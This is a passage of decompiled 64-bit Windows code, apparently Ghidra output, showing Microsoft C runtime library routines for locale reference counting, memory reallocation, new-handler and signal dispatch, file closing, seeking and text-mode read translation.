  return 0x7fffffff;
}


// Function: __acrt_locale_free_lc_time_if_unreferenced

/* Library Function - Single Match
    __acrt_locale_free_lc_time_if_unreferenced
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_locale_free_lc_time_if_unreferenced(undefined **param_1)

{
  if (((param_1 != (undefined **)0x0) && (param_1 != &PTR_DAT_1400211b0)) &&
     (*(int *)((longlong)param_1 + 0x15c) == 0)) {
    __acrt_locale_free_time(param_1);
    FUN_14000f150(param_1);
  }
  return;
}


// Function: __acrt_locale_release_lc_time_reference

/* Library Function - Single Match
    __acrt_locale_release_lc_time_reference
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

int __acrt_locale_release_lc_time_reference(undefined **param_1)

{
  int *piVar1;
  int iVar2;
  
  if ((param_1 != (undefined **)0x0) && (param_1 != &PTR_DAT_1400211b0)) {
    LOCK();
    piVar1 = (int *)((longlong)param_1 + 0x15c);
    iVar2 = *piVar1;
    *piVar1 = *piVar1 + -1;
    UNLOCK();
    return iVar2 + -1;
  }
  return 0x7fffffff;
}


// Function: __acrt_release_locale_ref

/* Library Function - Single Match
    __acrt_release_locale_ref
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_release_locale_ref(longlong param_1)

{
  int *piVar1;
  undefined8 *puVar2;
  longlong lVar3;
  
  if (param_1 != 0) {
    LOCK();
    *(int *)(param_1 + 0x10) = *(int *)(param_1 + 0x10) + -1;
    UNLOCK();
    piVar1 = *(int **)(param_1 + 0xe0);
    if (piVar1 != (int *)0x0) {
      LOCK();
      *piVar1 = *piVar1 + -1;
      UNLOCK();
    }
    piVar1 = *(int **)(param_1 + 0xf0);
    if (piVar1 != (int *)0x0) {
      LOCK();
      *piVar1 = *piVar1 + -1;
      UNLOCK();
    }
    piVar1 = *(int **)(param_1 + 0xe8);
    if (piVar1 != (int *)0x0) {
      LOCK();
      *piVar1 = *piVar1 + -1;
      UNLOCK();
    }
    piVar1 = *(int **)(param_1 + 0x100);
    if (piVar1 != (int *)0x0) {
      LOCK();
      *piVar1 = *piVar1 + -1;
      UNLOCK();
    }
    puVar2 = (undefined8 *)(param_1 + 0x38);
    lVar3 = 6;
    do {
      if (((undefined *)puVar2[-2] != &DAT_14004b3a8) &&
         (piVar1 = (int *)*puVar2, piVar1 != (int *)0x0)) {
        LOCK();
        *piVar1 = *piVar1 + -1;
        UNLOCK();
      }
      if ((puVar2[-3] != 0) && (piVar1 = (int *)puVar2[-1], piVar1 != (int *)0x0)) {
        LOCK();
        *piVar1 = *piVar1 + -1;
        UNLOCK();
      }
      puVar2 = puVar2 + 4;
      lVar3 = lVar3 + -1;
    } while (lVar3 != 0);
    __acrt_locale_release_lc_time_reference(*(undefined ***)(param_1 + 0x120));
  }
  return;
}


// Function: __acrt_update_thread_locale_data

/* Library Function - Single Match
    __acrt_update_thread_locale_data
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

undefined ** __acrt_update_thread_locale_data(void)

{
  longlong lVar1;
  undefined **ppuVar2;
  
  lVar1 = FUN_140010d6c();
  if (((DAT_14004b990 & *(uint *)(lVar1 + 0x3a8)) == 0) ||
     (ppuVar2 = *(undefined ***)(lVar1 + 0x90), ppuVar2 == (undefined **)0x0)) {
    __acrt_lock(4);
    ppuVar2 = _updatetlocinfoEx_nolock((longlong *)(lVar1 + 0x90),DAT_14004cb90);
    __acrt_unlock(4);
    if (ppuVar2 == (undefined **)0x0) {
                    /* WARNING: Subroutine does not return */
      FUN_14000ea48();
    }
  }
  return ppuVar2;
}


// Function: _updatetlocinfoEx_nolock

/* Library Function - Single Match
    _updatetlocinfoEx_nolock
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

undefined ** _updatetlocinfoEx_nolock(undefined8 *param_1,undefined **param_2)

{
  undefined **ppuVar1;
  
  if ((param_2 == (undefined **)0x0) || (param_1 == (undefined8 *)0x0)) {
    param_2 = (undefined **)0x0;
  }
  else {
    ppuVar1 = (undefined **)*param_1;
    if (ppuVar1 != param_2) {
      *param_1 = param_2;
      __acrt_add_locale_ref((longlong)param_2);
      if (((ppuVar1 != (undefined **)0x0) &&
          (__acrt_release_locale_ref((longlong)ppuVar1), *(int *)(ppuVar1 + 2) == 0)) &&
         (ppuVar1 != &PTR_DAT_14004b240)) {
        __acrt_free_locale(ppuVar1);
      }
    }
  }
  return param_2;
}


// Function: _recalloc_base

/* Library Function - Single Match
    _recalloc_base
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

LPVOID _recalloc_base(LPVOID param_1,ulonglong param_2,ulonglong param_3)

{
  __acrt_ptd *p_Var1;
  ulonglong uVar2;
  LPVOID pvVar3;
  ulonglong uVar4;
  
  if ((param_2 == 0) || (param_3 <= 0xffffffffffffffe0 / param_2)) {
    if (param_1 == (LPVOID)0x0) {
      uVar2 = 0;
    }
    else {
      uVar2 = _msize_base((longlong)param_1);
    }
    uVar4 = param_2 * param_3;
    pvVar3 = _realloc_base(param_1,uVar4);
    if ((pvVar3 != (LPVOID)0x0) && (uVar2 < uVar4)) {
      FUN_14001d600((undefined1 (*) [32])((longlong)pvVar3 + uVar2),0,uVar4 - uVar2);
    }
  }
  else {
    p_Var1 = FUN_14000f0a0();
    *(undefined4 *)p_Var1 = 0xc;
    pvVar3 = (LPVOID)0x0;
  }
  return pvVar3;
}


// Function: FUN_1400164f0

bool FUN_1400164f0(void)

{
  DAT_14004cbf8 = GetProcessHeap();
  return DAT_14004cbf8 != (HANDLE)0x0;
}


// Function: FUN_140016548

/* WARNING: Function: _guard_dispatch_icall replaced with injection: guard_dispatch_icall */

undefined8 FUN_140016548(undefined8 *param_1,undefined8 *param_2)

{
  undefined8 *in_RAX;
  undefined8 *puVar1;
  
  puVar1 = param_1;
  if (param_1 != param_2) {
    do {
      in_RAX = (undefined8 *)0x0;
      if (((code *)*puVar1 != (code *)0x0) &&
         (in_RAX = (undefined8 *)(*(code *)*puVar1)(), (char)in_RAX == '\0')) break;
      puVar1 = puVar1 + 2;
    } while (puVar1 != param_2);
    if (puVar1 != param_2) {
      if (puVar1 != param_1) {
        puVar1 = puVar1 + -1;
        do {
          if ((puVar1[-1] != 0) && ((code *)*puVar1 != (code *)0x0)) {
            (*(code *)*puVar1)(0);
          }
          in_RAX = puVar1 + -1;
          puVar1 = puVar1 + -2;
        } while (in_RAX != param_1);
      }
      return (ulonglong)in_RAX & 0xffffffffffffff00;
    }
  }
  return CONCAT71((int7)((ulonglong)in_RAX >> 8),1);
}


// Function: FUN_1400165c8

/* WARNING: Function: _guard_dispatch_icall replaced with injection: guard_dispatch_icall */

undefined8 FUN_1400165c8(longlong param_1,longlong param_2)

{
  undefined8 in_RAX;
  
  for (; param_1 != param_2; param_2 = param_2 + -0x10) {
    in_RAX = 0;
    if (*(code **)(param_2 + -8) != (code *)0x0) {
      in_RAX = (**(code **)(param_2 + -8))(0);
    }
  }
  return CONCAT71((int7)((ulonglong)in_RAX >> 8),1);
}


// Function: FUN_140016610

/* WARNING: Function: _guard_dispatch_icall replaced with injection: guard_dispatch_icall */

bool FUN_140016610(undefined8 param_1)

{
  int iVar1;
  code *pcVar2;
  bool bVar3;
  
  pcVar2 = (code *)FUN_140016660();
  bVar3 = false;
  if (pcVar2 != (code *)0x0) {
    iVar1 = (*pcVar2)(param_1);
    bVar3 = iVar1 != 0;
  }
  return bVar3;
}


// Function: FUN_140016650

void FUN_140016650(undefined8 param_1)

{
  DAT_14004cc00 = param_1;
  return;
}


// Function: FUN_140016660

ulonglong FUN_140016660(void)

{
  byte bVar1;
  ulonglong uVar2;
  
  __acrt_lock(0);
  bVar1 = (byte)DAT_14004b040 & 0x3f;
  uVar2 = DAT_14004cc00 ^ DAT_14004b040;
  __acrt_unlock(0);
  return uVar2 >> bVar1 | uVar2 << 0x40 - bVar1;
}


// Function: _set_new_handler

/* Library Function - Single Match
    _set_new_handler
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

ulonglong _set_new_handler(ulonglong param_1)

{
  byte bVar1;
  byte bVar2;
  ulonglong uVar3;
  
  __acrt_lock(0);
  bVar2 = (byte)DAT_14004b040 & 0x3f;
  uVar3 = DAT_14004b040 ^ DAT_14004cc00;
  bVar1 = 0x40 - bVar2 & 0x3f;
  DAT_14004cc00 = (param_1 >> bVar1 | param_1 << 0x40 - bVar1) ^ DAT_14004b040;
  __acrt_unlock(0);
  return uVar3 >> bVar2 | uVar3 << 0x40 - bVar2;
}


// Function: FUN_14001670c

ulonglong FUN_14001670c(undefined8 param_1,int *param_2,undefined8 param_3,int *param_4)

{
  byte bVar1;
  ulonglong uVar2;
  
  __acrt_lock(*param_2);
  bVar1 = (byte)DAT_14004b040 & 0x3f;
  uVar2 = DAT_14004cc18 ^ DAT_14004b040;
  __acrt_unlock(*param_4);
  return uVar2 >> bVar1 | uVar2 << 0x40 - bVar1;
}


// Function: __acrt_get_sigabrt_handler

/* Library Function - Single Match
    __acrt_get_sigabrt_handler
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_get_sigabrt_handler(void)

{
  undefined1 local_res8 [8];
  int local_res10 [2];
  int local_res18 [4];
  
  local_res10[0] = 3;
  local_res18[0] = 3;
  FUN_14001670c(local_res8,local_res18,local_res8,local_res10);
  return;
}


// Function: FUN_140016784

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_140016784(undefined8 param_1)

{
  _DAT_14004cc08 = param_1;
  _DAT_14004cc10 = param_1;
  DAT_14004cc18 = param_1;
  _DAT_14004cc20 = param_1;
  return;
}


// Function: FUN_1400167a4

/* WARNING: Function: _guard_dispatch_icall replaced with injection: guard_dispatch_icall */

undefined8 FUN_1400167a4(uint param_1)

{
  bool bVar1;
  longlong lVar2;
  longlong lVar3;
  byte bVar4;
  longlong lVar5;
  code *pcVar6;
  ulonglong *puVar7;
  __acrt_ptd *p_Var8;
  undefined4 local_res10;
  __acrt_ptd *p_Var9;
  
  p_Var9 = (__acrt_ptd *)0x0;
  p_Var8 = (__acrt_ptd *)0x0;
  local_res10 = 0;
  bVar1 = true;
  if (param_1 == 2) {
LAB_1400167fb:
    if (param_1 == 2) {
      puVar7 = (ulonglong *)&DAT_14004cc08;
    }
    else if (param_1 == 6) {
LAB_14001689d:
      puVar7 = &DAT_14004cc18;
      p_Var8 = p_Var9;
    }
    else if (param_1 == 0xf) {
      puVar7 = (ulonglong *)&DAT_14004cc20;
    }
    else if (param_1 == 0x15) {
      puVar7 = (ulonglong *)&DAT_14004cc10;
      p_Var8 = p_Var9;
    }
    else {
      if (param_1 == 0x16) goto LAB_14001689d;
      puVar7 = (ulonglong *)0x0;
      p_Var8 = p_Var9;
    }
  }
  else {
    if (param_1 != 4) {
      if (param_1 != 6) {
        if ((param_1 == 8) || (param_1 == 0xb)) goto LAB_14001682b;
        if ((param_1 != 0xf) && ((param_1 != 0x15 && (param_1 != 0x16)))) goto LAB_14001687d;
      }
      goto LAB_1400167fb;
    }
LAB_14001682b:
    p_Var8 = FUN_140010dcc();
    if (p_Var8 == (__acrt_ptd *)0x0) {
      return 0xffffffff;
    }
    lVar3 = *(longlong *)p_Var8;
    lVar2 = DAT_1400207a0 * 0x10 + lVar3;
    for (; lVar3 != lVar2; lVar3 = lVar3 + 0x10) {
      if (*(uint *)(lVar3 + 4) == param_1) goto LAB_140016878;
    }
    lVar3 = 0;
LAB_140016878:
    if (lVar3 == 0) {
LAB_14001687d:
      p_Var8 = FUN_14000f0a0();
      *(undefined4 *)p_Var8 = 0x16;
      FUN_14000eef8();
      return 0xffffffff;
    }
    puVar7 = (ulonglong *)(lVar3 + 8);
    bVar1 = false;
  }
  lVar3 = 0;
  if (bVar1) {
    __acrt_lock(3);
  }
  pcVar6 = (code *)*puVar7;
  if (bVar1) {
    bVar4 = (byte)DAT_14004b040 & 0x3f;
    pcVar6 = (code *)(((ulonglong)pcVar6 ^ DAT_14004b040) >> bVar4 |
                     ((ulonglong)pcVar6 ^ DAT_14004b040) << 0x40 - bVar4);
  }
  if (pcVar6 == (code *)0x1) goto LAB_140016986;
  if (pcVar6 == (code *)0x0) {
    if (bVar1) {
      __acrt_unlock(3);
    }
                    /* WARNING: Subroutine does not return */
    FUN_14000e27c(3);
  }
  if ((param_1 < 0xc) && ((0x910U >> (param_1 & 0x1f) & 1) != 0)) {
    lVar3 = *(longlong *)(p_Var8 + 8);
    *(longlong *)(p_Var8 + 8) = 0;
    if (param_1 == 8) {
      lVar2 = FUN_140010d6c();
      local_res10 = *(undefined4 *)(lVar2 + 0x10);
      lVar2 = FUN_140010d6c();
      *(undefined4 *)(lVar2 + 0x10) = 0x8c;
      goto LAB_14001693e;
    }
  }
  else {
LAB_14001693e:
    if (param_1 == 8) {
      lVar2 = DAT_1400207a8 * 0x10 + *(longlong *)p_Var8;
      lVar5 = DAT_1400207b0 * 0x10 + lVar2;
      for (; lVar2 != lVar5; lVar2 = lVar2 + 0x10) {
        *(undefined8 *)(lVar2 + 8) = 0;
      }
      goto LAB_140016986;
    }
  }
  *puVar7 = DAT_14004b040;
LAB_140016986:
  if (bVar1) {
    __acrt_unlock(3);
  }
  if (pcVar6 != (code *)0x1) {
    if (param_1 == 8) {
      lVar2 = FUN_140010d6c();
      (*pcVar6)(8,*(undefined4 *)(lVar2 + 0x10));
    }
    else {
      (*pcVar6)(param_1);
    }
    if (((param_1 < 0xc) && ((0x910U >> (param_1 & 0x1f) & 1) != 0)) &&
       (*(longlong *)(p_Var8 + 8) = lVar3, param_1 == 8)) {
      lVar3 = FUN_140010d6c();
      *(undefined4 *)(lVar3 + 0x10) = local_res10;
    }
  }
  return 0;
}


// Function: FUN_140016a00

undefined4 FUN_140016a00(ushort *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  
  if (param_1 != (ushort *)0x0) {
    iVar4 = 0;
    iVar5 = 0xe3;
    do {
      iVar2 = (iVar5 + iVar4) / 2;
      iVar3 = FUN_14001b060(param_1,(ushort *)(&PTR_DAT_1400239f0)[(longlong)iVar2 * 2],0x55);
      if (iVar3 == 0) {
        iVar5 = *(int *)(&DAT_1400239f8 + (longlong)iVar2 * 0x10);
        if (iVar5 < 0) {
          return 0;
        }
        if (0xe3 < (ulonglong)(longlong)iVar5) {
          return 0;
        }
        return *(undefined4 *)(&DAT_140021f90 + (longlong)iVar5 * 0x10);
      }
      iVar1 = iVar2 + -1;
      if (-1 < iVar3) {
        iVar4 = iVar2 + 1;
        iVar1 = iVar5;
      }
      iVar5 = iVar1;
    } while (iVar4 <= iVar5);
  }
  return 0;
}


// Function: FUN_140016aa8

ulonglong FUN_140016aa8(FILE *param_1,longlong *param_2)

{
  ulonglong uVar1;
  
  if (param_1 == (FILE *)0x0) {
    *(undefined1 *)(param_2 + 6) = 1;
    *(undefined4 *)((longlong)param_2 + 0x2c) = 0x16;
    FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,param_2);
  }
  else {
    if ((*(uint *)((longlong)&param_1->_base + 4) >> 0xc & 1) == 0) {
      FUN_14000a840((longlong)param_1);
      uVar1 = FUN_140016b24(param_1,param_2);
      FUN_14000a84c((longlong)param_1);
      return uVar1 & 0xffffffff;
    }
    FUN_14001b3a8(&param_1->_ptr);
  }
  return 0xffffffff;
}


// Function: FUN_140016b24

ulonglong FUN_140016b24(FILE *param_1,longlong *param_2)

{
  uint uVar1;
  ulonglong uVar2;
  ulonglong uVar3;
  
  if (param_1 == (FILE *)0x0) {
    *(undefined1 *)(param_2 + 6) = 1;
    *(undefined4 *)((longlong)param_2 + 0x2c) = 0x16;
    FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,param_2);
    uVar2 = 0xffffffff;
  }
  else {
    uVar2 = 0xffffffff;
    if ((*(uint *)((longlong)&param_1->_base + 4) >> 0xd & 1) != 0) {
      uVar2 = FUN_14000aae0(param_1,param_2);
      uVar2 = uVar2 & 0xffffffff;
      __acrt_stdio_free_buffer_nolock(&param_1->_ptr);
      uVar1 = _fileno(param_1);
      uVar3 = FUN_14001b214(uVar1,param_2);
      if ((int)uVar3 < 0) {
        uVar2 = 0xffffffff;
      }
      else if (param_1->_tmpfname != (char *)0x0) {
        FUN_14000f150(param_1->_tmpfname);
        param_1->_tmpfname = (char *)0x0;
      }
    }
    FUN_14001b3a8(&param_1->_ptr);
  }
  return uVar2;
}


// Function: FUN_140016bcc

ulonglong FUN_140016bcc(FILE *param_1)

{
  ulonglong uVar1;
  longlong lVar2;
  longlong local_48 [2];
  undefined1 local_38;
  undefined *local_30;
  undefined *puStack_28;
  char local_20;
  undefined4 local_1c;
  char local_18;
  undefined4 local_14;
  char local_10;
  
  local_48[0] = 0;
  local_20 = DAT_14004c410 == 0;
  local_38 = 0;
  local_18 = '\0';
  local_10 = '\0';
  if ((bool)local_20) {
    local_30 = PTR_PTR_14004b398;
    puStack_28 = PTR_DAT_14004b3a0;
  }
  uVar1 = FUN_140016aa8(param_1,local_48);
  if (local_20 == '\x02') {
    *(uint *)(local_48[0] + 0x3a8) = *(uint *)(local_48[0] + 0x3a8) & 0xfffffffd;
  }
  if (local_18 != '\0') {
    lVar2 = FUN_14000aa78(local_48);
    *(undefined4 *)(lVar2 + 0x20) = local_1c;
  }
  if (local_10 != '\0') {
    lVar2 = FUN_14000aa78(local_48);
    *(undefined4 *)(lVar2 + 0x24) = local_14;
  }
  return uVar1 & 0xffffffff;
}


// Function: FUN_140016c64

byte FUN_140016c64(uint param_1)

{
  __acrt_ptd *p_Var1;
  
  if (param_1 == 0xfffffffe) {
    p_Var1 = FUN_14000f0a0();
    *(undefined4 *)p_Var1 = 9;
  }
  else {
    if ((-1 < (int)param_1) && (param_1 < DAT_14004c920)) {
      return *(byte *)((&DAT_14004c520)[(ulonglong)(longlong)(int)param_1 >> 6] + 0x38 +
                      (ulonglong)(param_1 & 0x3f) * 0x48) & 0x40;
    }
    p_Var1 = FUN_14000f0a0();
    *(undefined4 *)p_Var1 = 9;
    FUN_14000eef8();
  }
  return 0;
}


// Function: FUN_140016cc4

longlong FUN_140016cc4(uint param_1,LARGE_INTEGER param_2,DWORD param_3,longlong *param_4)

{
  bool bVar1;
  longlong lVar2;
  
  if (param_1 == 0xfffffffe) {
    *(undefined1 *)(param_4 + 7) = 1;
    *(undefined4 *)((longlong)param_4 + 0x34) = 0;
    *(undefined1 *)(param_4 + 6) = 1;
    *(undefined4 *)((longlong)param_4 + 0x2c) = 9;
  }
  else {
    if (((int)param_1 < 0) || (DAT_14004c920 <= param_1)) {
      bVar1 = false;
    }
    else {
      bVar1 = true;
    }
    if (bVar1) {
      if ((*(byte *)((&DAT_14004c520)[(longlong)(int)param_1 >> 6] + 0x38 +
                    (ulonglong)(param_1 & 0x3f) * 0x48) & 1) != 0) {
        FUN_140015a38(param_1);
        lVar2 = -1;
        if ((*(byte *)((&DAT_14004c520)[(longlong)(int)param_1 >> 6] + 0x38 +
                      (ulonglong)(param_1 & 0x3f) * 0x48) & 1) == 0) {
          *(undefined1 *)(param_4 + 6) = 1;
          *(undefined4 *)((longlong)param_4 + 0x2c) = 9;
          *(undefined1 *)(param_4 + 7) = 1;
          *(undefined4 *)((longlong)param_4 + 0x34) = 0;
        }
        else {
          lVar2 = FUN_140016de4(param_1,param_2,param_3,(longlong)param_4);
        }
        FUN_140015a60(param_1);
        return lVar2;
      }
    }
    *(undefined1 *)(param_4 + 7) = 1;
    *(undefined4 *)((longlong)param_4 + 0x34) = 0;
    *(undefined1 *)(param_4 + 6) = 1;
    *(undefined4 *)((longlong)param_4 + 0x2c) = 9;
    FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,param_4);
  }
  return -1;
}


// Function: FUN_140016de4

longlong FUN_140016de4(uint param_1,LARGE_INTEGER param_2,DWORD param_3,longlong param_4)

{
  byte *pbVar1;
  BOOL BVar2;
  DWORD DVar3;
  HANDLE hFile;
  LARGE_INTEGER local_18 [2];
  
  hFile = (HANDLE)FUN_140015b44(param_1);
  if (hFile == (HANDLE)0xffffffffffffffff) {
    *(undefined1 *)(param_4 + 0x30) = 1;
    *(undefined4 *)(param_4 + 0x2c) = 9;
  }
  else {
    local_18[0].QuadPart = 0;
    BVar2 = SetFilePointerEx(hFile,param_2,local_18,param_3);
    if (BVar2 == 0) {
      DVar3 = GetLastError();
      FUN_14000f058(DVar3,param_4);
    }
    else if (local_18[0].QuadPart != -1) {
      pbVar1 = (byte *)((&DAT_14004c520)[(longlong)(int)param_1 >> 6] + 0x38 +
                       (ulonglong)(param_1 & 0x3f) * 0x48);
      *pbVar1 = *pbVar1 & 0xfd;
      return (longlong)local_18[0].s;
    }
  }
  return -1;
}


// Function: FUN_140016e94

longlong FUN_140016e94(uint param_1,LARGE_INTEGER param_2,DWORD param_3)

{
  longlong lVar1;
  longlong lVar2;
  longlong local_48 [2];
  undefined1 local_38;
  undefined *local_30;
  undefined *puStack_28;
  char local_20;
  undefined4 local_1c;
  char local_18;
  undefined4 local_14;
  char local_10;
  
  local_48[0] = 0;
  local_20 = DAT_14004c410 == 0;
  local_38 = 0;
  local_18 = '\0';
  local_10 = '\0';
  if ((bool)local_20) {
    local_30 = PTR_PTR_14004b398;
    puStack_28 = PTR_DAT_14004b3a0;
  }
  lVar1 = FUN_140016cc4(param_1,param_2,param_3,local_48);
  if (local_20 == '\x02') {
    *(uint *)(local_48[0] + 0x3a8) = *(uint *)(local_48[0] + 0x3a8) & 0xfffffffd;
  }
  if (local_18 != '\0') {
    lVar2 = FUN_14000aa78(local_48);
    *(undefined4 *)(lVar2 + 0x20) = local_1c;
  }
  if (local_10 != '\0') {
    lVar2 = FUN_14000aa78(local_48);
    *(undefined4 *)(lVar2 + 0x24) = local_14;
  }
  return lVar1;
}


// Function: FUN_140016f30

longlong FUN_140016f30(uint param_1,LARGE_INTEGER param_2,DWORD param_3)

{
  longlong lVar1;
  longlong lVar2;
  longlong local_48 [2];
  undefined1 local_38;
  undefined *local_30;
  undefined *puStack_28;
  char local_20;
  undefined4 local_1c;
  char local_18;
  undefined4 local_14;
  char local_10;
  
  local_48[0] = 0;
  local_20 = DAT_14004c410 == 0;
  local_38 = 0;
  local_18 = '\0';
  local_10 = '\0';
  if ((bool)local_20) {
    local_30 = PTR_PTR_14004b398;
    puStack_28 = PTR_DAT_14004b3a0;
  }
  lVar1 = FUN_140016de4(param_1,param_2,param_3,(longlong)local_48);
  if (local_20 == '\x02') {
    *(uint *)(local_48[0] + 0x3a8) = *(uint *)(local_48[0] + 0x3a8) & 0xfffffffd;
  }
  if (local_18 != '\0') {
    lVar2 = FUN_14000aa78(local_48);
    *(undefined4 *)(lVar2 + 0x20) = local_1c;
  }
  if (local_10 != '\0') {
    lVar2 = FUN_14000aa78(local_48);
    *(undefined4 *)(lVar2 + 0x24) = local_14;
  }
  return lVar1;
}


// Function: FUN_140016fd4

undefined2 FUN_140016fd4(undefined2 param_1)

{
  bool bVar1;
  BOOL BVar2;
  undefined7 extraout_var;
  undefined2 local_res8 [4];
  DWORD local_res10 [6];
  
  local_res8[0] = param_1;
  bVar1 = __dcrt_lowio_ensure_console_output_initialized();
  if ((int)CONCAT71(extraout_var,bVar1) != 0) {
    local_res10[0] = 0;
    BVar2 = __dcrt_write_console(local_res8,1,local_res10);
    if (BVar2 != 0) {
      return local_res8[0];
    }
  }
  return 0xffff;
}


// Function: FUN_140017014

int FUN_140017014(uint param_1,short *param_2,longlong param_3)

{
  byte *pbVar1;
  byte bVar2;
  longlong lVar3;
  HANDLE hFile;
  short *psVar4;
  BOOL BVar5;
  ulonglong uVar6;
  short *psVar7;
  short sVar8;
  short *psVar9;
  longlong lVar10;
  longlong lVar11;
  short local_res8 [4];
  short local_res10 [4];
  DWORD local_res18 [2];
  
  lVar10 = 0;
  uVar6 = (ulonglong)(param_1 & 0x3f);
  lVar11 = (longlong)(int)param_1 >> 6;
  lVar3 = (&DAT_14004c520)[lVar11];
  hFile = *(HANDLE *)(lVar3 + 0x28 + uVar6 * 0x48);
  if ((param_3 == 0) || (*param_2 != 10)) {
    pbVar1 = (byte *)(lVar3 + 0x38 + uVar6 * 0x48);
    *pbVar1 = *pbVar1 & 0xfb;
  }
  else {
    pbVar1 = (byte *)(lVar3 + 0x38 + uVar6 * 0x48);
    *pbVar1 = *pbVar1 | 4;
  }
  psVar9 = param_2;
  psVar4 = param_2;
  do {
    if (param_2 + param_3 <= psVar4) goto LAB_1400171ee;
    sVar8 = *psVar4;
    if (sVar8 == 0x1a) {
      bVar2 = *(byte *)((&DAT_14004c520)[lVar11] + 0x38 + (ulonglong)(param_1 & 0x3f) * 0x48);
      if ((bVar2 & 0x40) != 0) {
        *psVar9 = 0x1a;
        goto LAB_1400171eb;
      }
      *(byte *)((&DAT_14004c520)[lVar11] + 0x38 + (ulonglong)(param_1 & 0x3f) * 0x48) = bVar2 | 2;
      goto LAB_1400171ee;
    }
    psVar7 = psVar4 + 1;
    if (sVar8 == 0xd) {
      if (param_2 + param_3 <= psVar7) {
        local_res8[0] = 0;
        local_res18[0] = 0;
        BVar5 = ReadFile(hFile,local_res8,2,local_res18,(LPOVERLAPPED)0x0);
        if ((BVar5 == 0) || (local_res18[0] == 0)) {
LAB_1400171b2:
          *psVar9 = 0xd;
          goto LAB_1400171eb;
        }
        if ((*(byte *)((&DAT_14004c520)[lVar11] + 0x38 + uVar6 * 0x48) & 0x48) == 0) {
          if ((local_res8[0] != 10) || (psVar9 != param_2)) {
            FUN_140016f30(param_1,(LARGE_INTEGER)0xfffffffffffffffe,1);
            if (local_res8[0] != 10) goto LAB_1400171b2;
            goto LAB_1400171ee;
          }
        }
        else if (local_res8[0] != 10) {
          local_res10[0] = local_res8[0];
          *psVar9 = 0xd;
          do {
            *(undefined1 *)
             ((&DAT_14004c520)[lVar11] + (ulonglong)(param_1 & 0x3f) * 0x48 + 0x3a + lVar10) =
                 *(undefined1 *)((longlong)local_res10 + lVar10);
            lVar10 = lVar10 + 1;
          } while (lVar10 < 2);
          *(undefined1 *)((&DAT_14004c520)[lVar11] + 0x3c + (ulonglong)(param_1 & 0x3f) * 0x48) = 10
          ;
LAB_1400171eb:
          psVar9 = psVar9 + 1;
LAB_1400171ee:
          return (int)((longlong)psVar9 - (longlong)param_2 >> 1) * 2;
        }
        *psVar9 = 10;
        goto LAB_1400171eb;
      }
      if (*psVar7 == 10) {
        psVar7 = psVar4 + 2;
        sVar8 = 10;
      }
    }
    *psVar9 = sVar8;
    psVar9 = psVar9 + 1;
    psVar4 = psVar7;
  } while( true );
}


// Function: FUN_140017210

int FUN_140017210(uint param_1,byte *param_2,longlong param_3)

{
  byte bVar1;
  longlong lVar2;
  HANDLE hFile;
  BOOL BVar3;
  DWORD DVar4;
  byte *pbVar5;
  __acrt_ptd *p_Var6;
  int iVar7;
  byte *pbVar8;
  byte *pbVar9;
  uint uVar10;
  ulonglong uVar11;
  longlong lVar12;
  char local_res8 [8];
  DWORD local_res10 [2];
  
  lVar12 = (longlong)(int)param_1 >> 6;
  uVar11 = (ulonglong)(param_1 & 0x3f);
  lVar2 = (&DAT_14004c520)[lVar12];
  hFile = *(HANDLE *)(lVar2 + 0x28 + uVar11 * 0x48);
  if ((param_3 == 0) || (*param_2 != 10)) {
    pbVar8 = (byte *)(lVar2 + 0x38 + uVar11 * 0x48);
    *pbVar8 = *pbVar8 & 0xfb;
  }
  else {
    pbVar8 = (byte *)(lVar2 + 0x38 + uVar11 * 0x48);
    *pbVar8 = *pbVar8 | 4;
  }
  pbVar8 = param_2;
  pbVar9 = param_2;
  do {
    if (param_2 + param_3 <= pbVar9) {
LAB_14001737c:
      iVar7 = (int)pbVar8 - (int)param_2;
      if (iVar7 == 0) {
        return 0;
      }
      if (*(char *)((&DAT_14004c520)[lVar12] + 0x39 + uVar11 * 0x48) != '\0') {
        pbVar8 = param_2 + iVar7;
        if ((char)pbVar8[-1] < '\0') {
          uVar10 = 1;
          for (pbVar8 = pbVar8 + -1;
              (((&DAT_14004b9a0)[*pbVar8] == '\0' && (uVar10 < 5)) && (param_2 <= pbVar8));
              pbVar8 = pbVar8 + -1) {
            uVar10 = uVar10 + 1;
          }
          if ((&DAT_14004b9a0)[*pbVar8] == '\0') {
            p_Var6 = FUN_14000f0a0();
            *(undefined4 *)p_Var6 = 0x2a;
            return -1;
          }
          if ((int)(char)(&DAT_14004b9a0)[*pbVar8] + 1U == uVar10) {
            pbVar8 = pbVar8 + uVar10;
          }
          else if ((*(byte *)((&DAT_14004c520)[lVar12] + 0x38 + (ulonglong)(param_1 & 0x3f) * 0x48)
                   & 0x48) == 0) {
            FUN_140016f30(param_1,(LARGE_INTEGER)(longlong)(int)-uVar10,1);
          }
          else {
            pbVar9 = pbVar8 + 1;
            *(byte *)((&DAT_14004c520)[lVar12] + 0x3a + (ulonglong)(param_1 & 0x3f) * 0x48) =
                 *pbVar8;
            if (1 < uVar10) {
              bVar1 = *pbVar9;
              pbVar9 = pbVar8 + 2;
              *(byte *)((&DAT_14004c520)[lVar12] + 0x3b + (ulonglong)(param_1 & 0x3f) * 0x48) =
                   bVar1;
            }
            if (uVar10 == 3) {
              bVar1 = *pbVar9;
              pbVar9 = pbVar9 + 1;
              *(byte *)((&DAT_14004c520)[lVar12] + 0x3c + (ulonglong)(param_1 & 0x3f) * 0x48) =
                   bVar1;
            }
            pbVar8 = pbVar9 + -(ulonglong)uVar10;
          }
        }
        iVar7 = FUN_14001516c(0xfde9,0);
        if (iVar7 == 0) {
